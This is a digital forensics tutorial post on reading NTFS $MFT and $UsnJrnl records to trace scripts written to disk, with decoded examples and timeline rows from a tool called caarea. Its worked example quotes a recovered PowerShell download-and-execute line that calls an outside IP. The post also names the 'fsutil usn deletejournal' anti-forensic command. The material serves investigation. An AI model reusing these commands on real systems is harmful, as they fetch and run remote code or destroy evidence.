---
layout: post
title: "$MFT and $UsnJrnl: executables and scripts written to disk"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 190
lang: en
ref: windows-mft-usnjrnl-executables
tags: [windows, mft, usnjrnl, execution, artifacts]
description: "Reconstruct a file’s history using MFT records, rename pairs and USN reason flags."
comments: true
last_modified_at: 2026-12-24 12:00:00 +0100
---

The carving pass in the film recovered 1,118 USN file creation entries. How many still resolve to a reliable path? That depends on the file reference and sequence number.

## Where it lives

| File | Path | Notes |
|------|------|-------|
| `$MFT` | root of every NTFS volume | Always present. Hidden from Explorer; a forensic tool or a triage collector copies it |
| `$UsnJrnl:$J` | `$Extend\$UsnJrnl`, data stream `$J` | Present when the journal is active on the volume. Collectors save it as `$J` or `$UsnJrnl%3A$J` |

Both are locked on a running system. You get them from a disk image or from a triage package.

## What it records

An `$MFT` record holds the attributes of one file. Two of them carry times:

| Attribute | Times | Who writes them |
|-----------|-------|-----------------|
| `$STANDARD_INFORMATION` (`$SI`) | created, modified, record changed, accessed | Windows, and any program through the normal API. Timestomping tools change these |
| `$FILE_NAME` (`$FN`) | the same four | The kernel, when the name is created, renamed or moved. A program cannot set them through the normal API |

The record also holds the name, the reference to the parent folder, the size, and a flag that says whether the record is in use. When a file is deleted the flag is cleared and the record stays as it was until NTFS reuses it. A file small enough to fit inside its record has its content there (resident data), so a deleted short script can still be read.

A USN record holds one change:

| Field | Meaning |
|-------|---------|
| Timestamp | When the change was written |
| File name | Name only, no folder |
| File reference, parent reference | `$MFT` record number of the file and of its folder |
| Reason | Flags: `FILE_CREATE`, `DATA_EXTEND`, `DATA_OVERWRITE`, `DATA_TRUNCATION`, `RENAME_OLD_NAME`, `RENAME_NEW_NAME`, `FILE_DELETE`, `CLOSE`... |
| Attributes | File or directory, hidden, system... |

All these times are FILETIME values in **UTC**.

## Connecting a file reference to a process

You can state:

- A file with that name existed in that folder, with its size and its creation and modification times.
- With the journal: the moment it was created, renamed, modified and deleted, in order.
- Windows rewrites the Prefetch file of a program about ten seconds after the program starts. A journal record for `NAME.EXE-HASH.pf` is therefore a run of that program, and the journal keeps it after the Prefetch folder has dropped the file.
- `$SI` created earlier than `$FN` created means the file arrived with times older than its arrival: it was copied or extracted keeping its original dates, or it was timestomped.

You cannot state:

- That a file ran because it exists. A written executable is context, not execution.
- Who wrote it. Neither source records the account or the process.
- Anything older than the journal. The journal has a maximum size and NTFS discards the oldest records; on a busy volume it may cover only a few days.

What an attacker does: changes `$SI` times with a timestomping tool, deletes the files, or deletes the journal (`fsutil usn deletejournal`). A freed `$MFT` record is overwritten as soon as NTFS reuses it for a new file.

## A worked example

An `$MFT` record and three journal records, decoded:

```
$MFT record 91342 (not in use)
  $FN name      upd.ps1   parent: Users\alice\AppData\Local\Temp
  $SI created   2026-11-03 09:14:07.0000000
  $SI modified  2026-11-03 09:14:07.0000000
  $FN created   2026-12-02 21:40:51.2248170
  $DATA         212 bytes, resident

$UsnJrnl:$J
  2026-12-02 21:40:51.224817  upd.ps1                     DATA_EXTEND+FILE_CREATE+CLOSE
  2026-12-02 21:41:05.530112  POWERSHELL.EXE-022A1004.pf  DATA_EXTEND+DATA_TRUNCATION+CLOSE
  2026-12-02 21:52:30.871440  upd.ps1                     FILE_DELETE+CLOSE
```

The rows caarea writes:

```csv
"2026-11-03T09:14:07.000000Z","WS01","ntfs:mft:created:deleted",0,"deleted","","","C:\Users\alice\AppData\Local\Temp\upd.ps1","","","",0,"File created (record freed, file deleted): size 212; MFT #91342 seq 5; $SI created before $FN created (2026-12-02T21:40:51.224817Z): copied with old times or timestomped; zeroed sub-second times; content: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')","C/$MFT",,,,,
"2026-12-02T21:40:51.224817Z","WS01","ntfs:usn:file_create",0,"live","","","C:\Users\alice\AppData\Local\Temp\upd.ps1","","","",0,"Executable written: upd.ps1 | USN DATA_EXTEND+FILE_CREATE+CLOSE | MFT #91342 | C:\Users\alice\AppData\Local\Temp\upd.ps1","C/$Extend/$J",,,,,
"2026-12-02T21:41:05.530112Z","WS01","ntfs:usn:prefetch_updated",0,"live","","","POWERSHELL.EXE","","","",0,"Program run (Prefetch file rewritten): POWERSHELL.EXE (POWERSHELL.EXE-022A1004.pf) | USN DATA_EXTEND+DATA_TRUNCATION+CLOSE | MFT #51877 | C:\Windows\Prefetch\POWERSHELL.EXE-022A1004.pf","C/$Extend/$J",,,,,
"2026-12-02T21:52:30.871440Z","WS01","ntfs:usn:file_delete",0,"live","","","C:\Users\alice\AppData\Local\Temp\upd.ps1","","","",0,"Executable deleted: upd.ps1 | USN FILE_DELETE+CLOSE | MFT #91342 | C:\Users\alice\AppData\Local\Temp\upd.ps1","C/$Extend/$J",,,,,
```

How to read them:

- The `$MFT` row sits at 3 November because its time is `$SI` created, the forged one. The note in `commandline` gives the `$FN` time, 2 December 21:40:51, which matches the journal row. That is the real arrival.
- `state` is `deleted`: the record was free. The script was 212 bytes, so its content was still inside the record and is quoted.
- The `prefetch_updated` row says PowerShell ran fourteen seconds after the script was written. It does not say PowerShell ran that script. The proximity is a lead to confirm with other sources.

## Reading the CAAREA rows

caarea does not write a row per file. From the `$MFT` it keeps:

- Files with these extensions: `exe`, `dll`, `sys`, `com`, `scr`, `pif`, `cpl`, `ocx`, `bat`, `cmd`, `ps1`, `psm1`, `vbs`, `vbe`, `js`, `jse`, `wsf`, `wsh`, `hta`, `msi`, `msp`, `jar`, `py`, `pyw`, `job`.
- Only outside the system folders. Skipped: the subfolders of `Windows` (except `Temp`, `Tasks`, `Prefetch`, `debug`, `tracing`, `Logs`, `Panther` and `System32\Tasks`), `Program Files`, `Program Files (x86)`, `ProgramData\Microsoft`, `ProgramData\Package Cache`, `$Windows.~BT`, `$Windows.~WS`, `Windows.old`, `Recovery`, `System Volume Information`, and package trees such as `node_modules` or `site-packages`. A file directly in `C:\Windows` is kept.
- Forensic files wherever they are: `.pf`, `.evtx`, registry hives and their logs, `ConsoleHost_history.txt`, `Report.wer`, `MPLog-*`.

Each file gives a row at `$SI` created and, when it differs by more than two seconds, another at `$SI` modified.

| `artifact` | Meaning |
|------------|---------|
| `ntfs:mft:created`, `ntfs:mft:modified` | Record in use |
| `ntfs:mft:created:deleted`, `ntfs:mft:modified:deleted` | Freed record; `state` is `deleted` |
| `ntfs:usn:prefetch_created`, `ntfs:usn:prefetch_updated` | First run, later run |
| `ntfs:usn:file_create`, `ntfs:usn:file_modified`, `ntfs:usn:renamed`, `ntfs:usn:file_delete` | An executable or script outside the system folders |
| `ntfs:usn:log_cleared` | An `.evtx` or the PowerShell history truncated |
| `ntfs:usn:deleted` | A Prefetch file or another forensic file deleted |

The journal has names without folders. caarea takes the folders from the `$MFT` of the same volume; without it the path is `C:\[UNKNOWN]\name` and libraries, drivers and installers are left out. Paths are always written with `C:\`, whatever the letter of the volume was.

```bash
caarea -d <folder> -o timeline.csv
```

The rest of the sources and options are in [CAAREA in two minutes](/en/tools/caarea-execution/).

## Quick reference

| | |
|---|---|
| **Location** | `$MFT` in the volume root; `$Extend\$UsnJrnl:$J` |
| **Answers** | Which executable or script was written, renamed, deleted, and when |
| **Times** | UTC. `$SI` can be forged; compare with `$FN` and with the journal |
| **Does not record** | Process starts, accounts |
| **Retention** | `$MFT` records until reused; journal until its size limit |
| **caarea `artifact`** | `ntfs:mft:*`, `ntfs:usn:*` |

In the [second pass of the recording](/en/tools/caarea-carving/), the first recovered USN file creation row carries offset `0x20fd03910`. Keep the offset with the image so someone else can repeat the check.

**References** · [USN](https://learn.microsoft.com/en-us/windows/win32/fileio/change-journals) · [MFT](https://learn.microsoft.com/en-us/windows/win32/fileio/master-file-table)
